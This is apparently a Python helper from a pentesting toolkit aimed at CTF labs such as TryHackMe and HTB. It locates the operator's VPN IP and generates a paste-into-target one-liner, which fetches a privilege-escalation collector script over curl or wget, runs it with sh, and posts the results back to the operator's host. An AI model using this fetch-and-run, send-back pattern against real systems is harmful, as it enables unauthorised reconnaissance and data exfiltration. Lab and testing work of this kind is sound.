"""Access to the bundled collector script and the paste one-liner."""

from __future__ import annotations

import socket
from importlib import resources


def script_text() -> str:
    """The read-only collector shell script shipped in the package."""
    return resources.files("soul_toolkit").joinpath("data", "privesc-collect.sh").read_text(encoding="utf-8")


def local_ip() -> str:
    """Best guess at the address the target can reach us on.

    Prefers a VPN interface (tun0, as on TryHackMe/HTB), then the address used
    for the default route. Returns '<your-ip>' if nothing can be determined.
    """
    tun = _tun_ip()
    if tun:
        return tun
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(("10.255.255.255", 1))  # no packets are sent; just picks the route
            return s.getsockname()[0]
        finally:
            s.close()
    except OSError:
        return "<your-ip>"


def _tun_ip() -> str:
    """Read a tun0/tun1 IPv4 from /proc/net if present (Linux, no external tools)."""
    try:
        import fcntl  # Linux-only; absent on macOS CI, where we fall back cleanly
        import struct

        for name in ("tun0", "tun1"):
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                packed = struct.pack("256s", name.encode()[:15])
                addr = fcntl.ioctl(s.fileno(), 0x8915, packed)  # SIOCGIFADDR
                return socket.inet_ntoa(addr[20:24])
            except OSError:
                continue
            finally:
                s.close()
    except (ImportError, OSError):
        pass
    return ""


def oneliner(ip: str, port: int, *, wget: bool = False) -> str:
    """The command to paste in the target shell: fetch, run, send results back."""
    base = f"http://{ip}:{port}"
    if wget:
        return (f"wget -qO- {base}/c | sh 2>/dev/null | "
                f"wget -qO- --post-data \"$(cat)\" {base}/r >/dev/null 2>&1")
    return f"curl -s {base}/c | sh 2>/dev/null | curl -s --data-binary @- {base}/r >/dev/null"
